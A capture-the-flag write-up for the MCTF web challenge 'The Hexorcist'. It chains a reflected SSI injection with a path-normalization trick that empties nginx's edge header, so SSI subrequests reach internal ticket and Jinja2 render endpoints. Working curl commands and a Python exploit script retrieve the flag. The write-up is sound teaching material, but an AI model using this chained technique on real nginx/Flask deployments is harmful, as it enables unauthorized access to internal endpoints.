# The Hexorcist (MCTF)

- **Category:** Web
- **Target:** `http://10.240.5.35:1024`
- **Flag:** `MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}`

## Summary

Nginx enables SSI on `/` and `/portal/`, while `/internal/*` is marked `internal` and guarded by a Flask `X-Edge == "external"` check. The search page reflects `q` into the HTML with no SSI/HTML sanitization (only length and CR/LF/NUL checks). By requesting `/x/../portal/search?...` with `--path-as-is`, nginx normalizes the route to `/portal/search` (SSI on, reflected input) but keeps `$request_uri` starting with `/x/`, so the `map $request_uri $edge_tag` produces an empty edge tag. SSI subrequests to `/internal/*` therefore bypass both nginx `internal` exposure and the Flask edge guard.

The internal render endpoint evaluates Jinja2 in a sandbox with `docs=DocumentDesk()`. A valid ticket from `/internal/ticket` allows `docs.read(ticket, "ops/console")` to return the flag.

## Key source observations

- `nginx/default.conf`
  - `map $request_uri $edge_tag { default ""; ~^/portal/ "external"; }`
  - `ssi on` on `/` and `/portal/`
  - `/internal/` and `/fragments/` are `internal;`
  - `proxy_set_header X-Edge $edge_tag;`
- `backend/app.py`
  - `/portal/search?q=...` reflects `q` raw into HTML (filters: len>420, NUL, CR, LF)
  - `/internal/ticket` and `/internal/render` call `guarded_internal()` which blocks when `X-Edge == external`
  - `/internal/render?tpl=...` renders with `SandboxedEnvironment(undefined=StrictUndefined, autoescape=True).from_string(tpl).render(docs=desk)`
  - `DocumentDesk.read(ticket, "ops/console")` returns `FLAG` for a valid ticket

## Exploit

### 1) Confirm SSI injection and edge-tag bypass

```bash
curl -sS --path-as-is \
  "http://10.240.5.35:1024/x/../portal/search?q=%3C!--%23include%20virtual%3D%22%2Ffragments%2Ffooter%22%20--%3E" \
  | grep -B1 -A2 'No matches for:'
```

Observed: injected SSI include executes and renders the footer fragment.

### 2) Get internal ticket via SSI

```bash
curl -sS --path-as-is \
  "http://10.240.5.35:1024/x/../portal/search?q=%3C!--%23include%20virtual%3D%22%2Finternal%2Fticket%22%20--%3E" \
  | grep -oP 'No matches for: \K.*?(?=</p>)'
```

Example ticket: `91359d6892b5a648da9a8664`

### 3) Render flag through internal Jinja2 endpoint

```python
import http.client, urllib.parse, re

ticket = '91359d6892b5a648da9a8664'
tpl = "{{docs.read('" + ticket + "','ops/console')}}"
ssi = f'<!--#include virtual="/internal/render?tpl={urllib.parse.quote(tpl, safe="")}" -->'
q = urllib.parse.quote(ssi, safe='')

conn = http.client.HTTPConnection('10.240.5.35', 1024, timeout=10)
conn.request('GET', f'/x/../portal/search?q={q}')
body = conn.getresponse().read().decode('utf-8', errors='replace')
conn.close()

m = re.search(r'No matches for: (.*?)</p>', body, re.DOTALL)
print(m.group(1) if m else body[:500])
```

Output:

```text
MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}
```

## Root cause

- Reflected SSI in search content.
- Trusting `$request_uri` prefix for security-sensitive `X-Edge` classification while routing uses normalized URI.
- Powerful internal render endpoint reachable through SSI internal subrequests once the edge guard is bypassed.
